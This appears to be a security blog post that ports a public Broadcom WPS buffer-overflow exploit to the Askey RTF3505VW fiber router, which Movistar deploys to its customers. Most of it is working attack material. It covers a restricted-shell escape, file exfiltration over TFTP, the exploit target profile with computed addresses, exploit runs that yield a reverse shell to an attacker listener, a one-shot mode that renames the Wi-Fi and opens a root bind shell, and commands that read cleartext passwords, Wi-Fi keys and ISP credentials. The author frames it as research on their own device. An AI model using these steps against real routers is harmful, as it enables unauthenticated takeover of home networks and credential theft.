---
title: "WPS RCE on Movistar Router"
slug: "wps-rce-on-movistar-router"
date: 2026-12-08
tags: ["wireless", "exploit-dev", "mips", "router", "broadcom", "wps"]
summary: "One unauthenticated wireless command to rename the Wi-Fi, set a new password, and open a root shell on a Movistar GPON router — porting a public Broadcom WPS exploit to the Askey RTF3505VW."
showToc: true
draft: false
---

## Introduction

This post documents how I ported [WPSplinter](https://github.com/ricardojoserf/WPSplinter), a public proof-of-concept exploit for a Broadcom WPS vulnerability (originally targeting the MitraStar GPT-2541GNAC), to my own **Askey RTF3505VW** — the GPON HGU router that Movistar (Telefónica Spain) deploys to its fiber customers.

The end result: a **single unauthenticated wireless command** that renames the router's Wi-Fi network, sets a new password, and opens a root shell — all without being connected to the network first.

> [!warning] Disclaimer
> This research was performed exclusively on my own device, on my own LAN, for educational purposes. No networks or devices belonging to others were tested or targeted.

![Front of the Askey RTF3505VW router deployed by Movistar](router-front.jpg)

## Overview

**What I used:** the router itself, an Alfa AWUS036ACH adapter, scapy for frame injection, radare2 for static analysis and capstone to check the shellcode. Links are in [Tools Used](#tools-used).

**The plan:**

1. Extract `wps_monitor` from the router
2. Find the STA base address with radare2
3. Write the target profile for this router
4. Get a first reverse shell
5. See what an attacker can read once inside
6. Build the one-shot "pwn" mode: new Wi-Fi name and password, plus a bind shell

---

## The Vulnerability

The bug lives in Broadcom's `wps_monitor` daemon, specifically in the EAP-WSC fragment reassembly code inside `ap_eap_sm_process_sta_msg`. When the daemon receives fragmented WPS messages, it uses `sltu` (Set on Less Than Unsigned) to check whether the total bytes received so far have reached `declared_len` — the total length the sender announces in the first fragment. Crucially, **the code never checks `declared_len` against the actual buffer size** (2048 bytes). It only asks "have I received everything the sender promised?". By setting `declared_len = 0xFFFF` (65535), the answer is always "no" — the reassembly loop keeps accepting fragments and writing them past the end of the 2048-byte `.bss` buffer, because it thinks there are still ~63 KB left to receive.

The overflow overwrites three critical fields past the end of the reassembly buffer:

| Offset from STA base | What it controls |
|---|---|
| `+0x1044` | The `$a0` source register (loaded before `wps_get_mode` and `wps_processMsg`) |
| `+0x1048` | A function pointer (`jalr`'d at the top of `ap_eap_sm_process_sta_msg`) |
| `+0x104c` | The `ap_eap_sm_check_timer` callback |

By pointing `+0x1048` and `+0x104c` at our shellcode (which sits inside the same RWX `.bss` buffer), we get arbitrary code execution the next time either the message processor or the timer fires. `+0x1044` is pointed at a fake struct chain so the intermediate calls (`wps_get_mode`, `wps_processMsg`) return cleanly without crashing.

The attack requires **no authentication**: the attacker injects raw 802.11 frames in monitor mode, performs a fake WPS handshake (Auth → Assoc → EAP Identity → WSC_Start), and delivers the payload as fragmented EAP-WSC messages. The whole thing takes about 3 seconds.

![Diagram of the EAP-WSC fragment overflow: the reassembly buffer overflows into the three control fields of the STA struct](vuln-diagram.png)

![radare2 disassembly of the sltu bounds check in ap_eap_sm_process_sta_msg](r2-sltu-bounds-check.png)

---

## Step 1: Extracting the Binary

The first thing I needed was the `wps_monitor` binary from my specific firmware build (`ES_s00.00_g003_R3505VWSTD203_n43`). This router has an SSH service running with a restricted CLI:

```bash
ssh -oCiphers=+3des-cbc 1234@192.168.1.1
```

![SSH login dropping into the router's restricted CMS CLI](ssh-restricted-cli.png)

From the restricted CLI, escaping to a full shell:

```
tftp sh
```

![Escaping the restricted CLI to a BusyBox shell with tftp sh](ssh-cli-escape.png)

This gives a BusyBox root shell. From there I extracted the binary and its dependencies to my attack machine using TFTP:

```bash
# On the attack machine, start a TFTP server
python3 -m py3tftp -p 9069

# On the router shell
cd /bin
tftp -p -l wps_monitor 192.168.1.35 9069
tftp -p -l eapd 192.168.1.35 9069
cd /lib
tftp -p -l libc.so.0 192.168.1.35 9069
tftp -p -l libwps.so 192.168.1.35 9069
```

![TFTP upload commands running on the router shell](tftp-transfer-router.png)

![py3tftp server on the attack machine receiving the files](tftp-transfer-server.png)

For reproducibility, the SHA-256 of the extracted binary:

```
$ sha256sum wps_monitor
7169a0e8d78893e5994fc2d74154a750c1332084c36d4a3dd7f9e4e35c2fe79a  wps_monitor
```

![Extracted firmware files on the attack machine](extracted-firmware.png)

I also captured the process memory map, critical for confirming addresses later:

```bash
# BusyBox on this router has no awk — get the PID manually:
ps | grep wps_monitor | grep -v grep
#   <PID> root  /bin/wps_monitor
cat /proc/<PID>/maps
# Output (relevant line):
# 00436000-0043b000 rwxp  → .bss is RWX, shellcode runs in place
```

![/proc/PID/maps of wps_monitor showing the rwxp .bss mapping](proc-maps-rwxp.png)

---

## Step 2: Static Analysis — Finding the STA Base Address

The original WPSplinter targets the MitraStar at a hardcoded STA struct base (`0x438C60`). My router has a different firmware build, so this address is different. Everything else in the exploit — shellcode placement, fake struct chains, overflow field positions — is computed relative to this base. Get it wrong and the router crashes instead of giving you a shell.

I loaded the extracted `wps_monitor` into radare2 (the binary still has symbols, which is a gift):

```bash
r2 -a mips -b 32 -e cfg.bigendian=true firmware/wps_monitor
```

![radare2 binary info for wps_monitor: MIPS32 big-endian, symbols present](r2-binary-info.png)

The key function is `ap_eap_sm_init`, which allocates and initializes the STA struct:

```
[0x00413270]> s sym.ap_eap_sm_init
[0x00413270]> pdf
   ...
   0x00413284    8f9680e0     lw s6, -0x7f20(gp)      ; s6 = 0x430000 (loaded from GOT @ 0x435290)
   0x00413290    26d378b0     addiu s3, s6, 0x78b0    ; s3 = 0x4378b0
   ...
   0x004132c8    24061054     addiu a2, zero, 0x1054  ; struct size
   0x004132cc    0320f809     jalr t9                 ; memset(0x4378b0, 0, 0x1054)
```

![radare2 disassembly of ap_eap_sm_init showing the STA base and struct size](r2-ap-eap-sm-init.png)

**STA base = `0x004378B0`**. The struct is 0x1054 bytes, which matches the original — every relative offset from the MitraStar profile applies directly. Confirmed with `axt` that the pointer at `0x4378a0` is written exactly once (`sw s3, 0x78a0(s5)`) and read everywhere else.

The three overflow fields that the exploit overwrites:

![The three overflow fields at STA+0x1044, +0x1048 and +0x104c in radare2](r2-overflow-fields.png)

---

## Step 3: Writing the ASKEY Profile

The port came down to adding one target profile to the exploit:

```python
ASKEY_RTF3505VW = WPSTarget(
    key="askey_rtf3505vw",
    name="Askey RTF3505VW / Movistar GPON HGU (build ES_s00.00_g003_R3505VWSTD203_n43)",
    arch="mips32be",
    binary_path="/bin/wps_monitor",
    sta_addr=0x004378B0,       # ← the ONE value that changed
)
```

Derived addresses (computed automatically from `sta_addr`):

```
sc_addr       = 0x004380D4   (shellcode)
fake_struct   = 0x004381D4   (a0 → walks wps_get_mode cleanly)
fake_level2   = 0x004382D4   (second-level indirection)
overflow at STA+0x1044 = 0x4388F4, +0x1048 = 0x4388F8, +0x104c = 0x4388FC
```

![The ASKEY_RTF3505VW target profile added to WPSplinter](askey-profile-code.png)

---

## Step 4: First Successful Shell

After the digit-transposition fix, the first clean shot gave:

```
$ sudo ~/venvs/scapy/bin/python3 modified/WPSplinter.py \
    -i alfa -b AA:BB:CC:DD:EE:FF \
    -t askey_rtf3505vw --mode rce --lhost 192.168.1.35 --lport 4444

[*] Payload:  Reverse shell → 192.168.1.35:4444
[*] ESSID: MOVISTAR_XXXX
[*] Authentication OK
[*] Association OK
[*] EAP Identity exchange started
[*] WSC session established
[*] Sending overflow + trigger frames ...

  [+] PAYLOAD DELIVERED

$ nc -lvnp 4444
Connection received on 192.168.1.1 35122
pwd
/
ls
bin  cferam.003  data  debug  dev  etc  ...
```

![Split view: exploit delivering the payload and the netcat listener receiving the root shell](first-shell-split.png)

**Unauthenticated root code execution** on my own router, over the air, in ~3 seconds.

---

## Step 5: Post-Exploitation — What's on the Router

With root code execution confirmed, it's time to demonstrate impact. The post-exploitation below was done over SSH (`ssh -oCiphers=+3des-cbc 1234@192.168.1.1` → `tftp sh`) rather than the reverse shell — the SSH path is more stable for running multiple commands and doesn't require burning an exploit shot each time. Everything shown here would work identically from the reverse shell.

### Cleartext Passwords in /etc/passwd

```
cat /etc/passwd
1234:[password]:0:0:Administrator:/:/bin/sh
telefonica:telefonica:0:0::/:/bin/sh
```

No `/etc/shadow`. Passwords stored in **cleartext in field 2** of `/etc/passwd`. Two UID-0 accounts, one with a trivially guessable ISP maintenance password. This is an independent finding — anyone who can reach SSH doesn't need the WPS exploit.

![/etc/passwd with cleartext passwords for two UID-0 accounts (censored)](etc-passwd-censored.png)

### Wi-Fi PSK Recovery

```bash
export LD_LIBRARY_PATH=/lib:/lib/private:/usr/lib
nvram get wl0_wpa_psk    # → [primary Wi-Fi password]
nvram get wl1_wpa_psk    # → [5GHz password, same]
nvram get wl0.1_wpa_psk  # → [hidden "INV" network password]
```

![Wi-Fi PSKs read from nvram (censored)](nvram-psk-censored.png)

### ISP Credentials

TR-069 ACS and PPPoE credentials are also in nvram — the full ISP management channel credentials, readable with a single command.

![TR-069 and PPPoE credentials read from nvram (censored)](nvram-tr069-pppoe.png)

### Full Configuration Dump

The complete router configuration lives in `/data/psi` — a Broadcom PSI file (LZW-compressed XML). Exfiltrated via TFTP and decoded offline to 111 KB of XML (`DslCpeConfig`), containing every password, certificate, and setting on the device.

---

## Step 6: The One-Shot "Pwn" Mode

I wanted something more dramatic than a blind shell: **change the router's Wi-Fi name and password with a single unauthenticated shot, then get a root shell by joining the new network.**

### Key Discovery

Through testing, I found that:

```bash
nvram set wl0_ssid=pwned
nvram set wl0_wpa_psk=12345678
nvram commit
```

...is **all you need**. The `nvram commit` triggers a Broadcom radio reconfiguration hook that re-applies the SSID and WPA key live. No need to restart `nas` (the WPA authenticator) or cycle the radio.

> [!warning] Don't kill `nas`
> Killing `nas` is **harmful**: it breaks WPA until the router reboots.

### Combined Shellcode: fork() + nvram + bind shell

The final shellcode (256 bytes, the full budget, MIPS32 big-endian, hand-assembled) does this in one shot:

```
alarm(0)                             ← cancel inherited timers (before fork)
socket(AF_INET, SOCK_STREAM, 0)
bind(0.0.0.0:31337)
listen(1)
fork()
├── child:  execve("/bin/sh", "-c", "nvram set wl0_ssid=pwned; ...")
│           exit()
└── parent: accept() → dup2(0,1,2) → execve("/bin/sh")
```

The `fork()` lets both things happen simultaneously: the child changes the Wi-Fi config and exits, while the parent blocks on `accept()` waiting for a connection. After the Wi-Fi changes, you join the `pwned` network and `nc 192.168.1.1 31337` → root shell.

A few lessons learned building this:

- **MIPS branch delay slots**: a `bnez` offset is counted from the delay slot, not from the branch instruction. Getting this off by one makes the child land on the wrong instruction. Cost me a debug cycle.
- **Inherited timers kill forked processes**: `wps_monitor` has active `SIGALRM` timers. After `fork()`, both processes inherit them. When they fire, the corrupted signal handler crashes the process. Fixed by adding `alarm(0)` **before** `fork()` — cancels pending timers for both parent and child.
- **Child does the work, parent does the shell**: the original design had it backwards (child = shell, parent = nvram), and the shell kept dying once the nvram side exited. Swapping the roles fixed it: the child runs nvram and exits cleanly, while the parent — the original `wps_monitor` process — blocks on `accept()` and then replaces itself with the shell via `execve`.

### The Fire Command

```bash
sudo ~/venvs/scapy/bin/python3 \
  modified/WPSplinter.py -i alfa -b AA:BB:CC:DD:EE:FF \
  --target askey_rtf3505vw --mode rce --pwn --bindport 31337
```

![Split view: exploit firing and the router's Wi-Fi changing](pwn-split-view.png)

Then from any device: join `pwned` (password `12345678`), and:

```bash
nc 192.168.1.1 31337
```

![Root bind shell on port 31337 after joining the pwned network](pwn-bind-shell.png)

![Wi-Fi network list showing the renamed "pwned" network](wifi-list-pwned.png)

![LAN scan from the pwned network showing port 31337 open on the router](lan-scan-pwned.png)

### Undo

From the shell, or via SSH over Ethernet:

```bash
export LD_LIBRARY_PATH=/lib:/lib/private:/usr/lib
nvram set wl0_ssid=MOVISTAR_XXXX
nvram set wl0_wpa_psk=OriginalPassword
nvram commit
```

Or simply reboot the router

---

## Step 7: Operational Notes

Things I learned the hard way during this project:

1. **scapy install location**: `sudo python3` doesn't see `--user` pip installs. The cleanest solution is a dedicated venv: `python3 -m venv ~/venvs/scapy && ~/venvs/scapy/bin/pip install scapy`, then run with `sudo ~/venvs/scapy/bin/python3`.

2. **RF-kill**: my Alfa adapter gets soft-blocked. `rfkill unblock <phy>` before every session.

3. **WPS lockdown**: the AP locks WPS after a failed attempt. The 75-second retry sometimes isn't enough. **Reboot the router** between attempts for a clean shot.

   ![Exploit output showing the WPS session locked after a failed attempt](wps-session-locked.png)

4. **BusyBox limitations**: v1.17.2 is severely stripped — no `tr`, `pidof`, `killall`, `awk`, `cut`, `sed`, `telnetd`. Scripts need `ps | grep '[p]attern' | while read p r; do kill "$p"; done` instead of `killall`.

5. **nvram needs libraries**: `/bin/nvram` links `libcms_dal.so` from `/lib/private/`. Always `export LD_LIBRARY_PATH=/lib:/lib/private:/usr/lib` first.

> [!note] One shot per boot
> The payload consumes `wps_monitor`: its process ends up as the shell (`execve`), so the daemon is gone and it doesn't reliably respawn. Reboot the router before the next attempt.

---

## Attack Chain Summary

```
         Attacker (monitor mode, no network access)
              │
              ▼
    ┌─────────────────────────────┐
    │  802.11 Frame Injection     │  No authentication needed
    │  Fake WPS Handshake         │  Auth → Assoc → EAP Identity
    └────────────┬────────────────┘
                 │
                 ▼
    ┌─────────────────────────────┐
    │  EAP-WSC Fragment Overflow  │  declared_len=0xFFFF bypasses
    │  Overwrite func ptr + a0    │  bounds check
    └────────────┬────────────────┘
                 │
                 ▼
    ┌─────────────────────────────┐
    │  Shellcode Execution (root) │  .bss is RWX, runs in place
    │  fork() → Wi-Fi change      │  SSID + PSK via nvram commit
    │         → bind shell :31337 │  accept() blocks for connection
    └────────────┬────────────────┘
                 │
                 ▼
    ┌─────────────────────────────┐
    │  Attacker joins "pwned" AP  │  Knows the new password
    │  nc 192.168.1.1 31337       │  Root shell
    └─────────────────────────────┘
```

---

## Conclusion

Porting the exploit came down to a single address, but finding the right one took most of the work. What I take away from it:

- **Check every hex constant from disassembly.** One transposed digit in `sta_addr` cost me hours and looked like a completely different bug.
- **"It looks broken" can be the environment, not the code.** The silent shell was a wrong `--lhost`, and the missing prompt was just the lack of a TTY.
- **An exploit inherits everything from the process it hijacks.** Timers, signal handlers and MIPS branch delay slots all had to be handled before the one-shot mode worked.

---
## Tools Used

- [WPSplinter](https://github.com/ricardojoserf/WPSplinter) — base exploit PoC (Ricardo José RF)
- [radare2](https://rada.re) — static analysis of `wps_monitor`
- [capstone](https://www.capstone-engine.org/) — MIPS32 shellcode verification
- [scapy](https://scapy.net/) — 802.11 frame injection
- Alfa AWUS036ACH — monitor-mode Wi-Fi adapter
- BusyBox shell on target + TFTP for file transfer

---

## Disclosure

The underlying vulnerability was discovered and reported by [Quentin Kaiser](https://github.com/qkaiser) (qkaiser). The proof-of-concept exploit, WPSplinter, was written by [Ricardo José RF](https://github.com/ricardojoserf/WPSplinter), originally targeting the MitraStar GPT-2541GNAC. This post documents porting that public PoC to a different hardware target (Askey RTF3505VW) — it is **not** a new vulnerability disclosure.

---

## Timeline

| Date | Milestone |
|---|---|
| Day 1 | Firmware extraction via SSH + TFTP. Radare2 analysis: found `sta_addr = 0x4378B0` |
| Day 2 | Profile written, first exploit attempt — crash (`SIGSEGV`, `BadVA=0x1c8`). Digit transposition in `sta_addr` identified and fixed |
| Day 3 | First successful reverse shell. Shellcode verified with capstone. Post-exploitation: cleartext passwords, Wi-Fi PSKs recovered |
| Day 4 | `--pwn` mode (fire-and-forget Wi-Fi change). Combined `--pwn --bindport` shellcode (fork + nvram + bind shell). Full chain verified |

---

*This research was performed on my own device for educational purposes. The vulnerability was reported by Quentin Kaiser; the PoC was written by Ricardo José RF. No devices belonging to others were tested.*
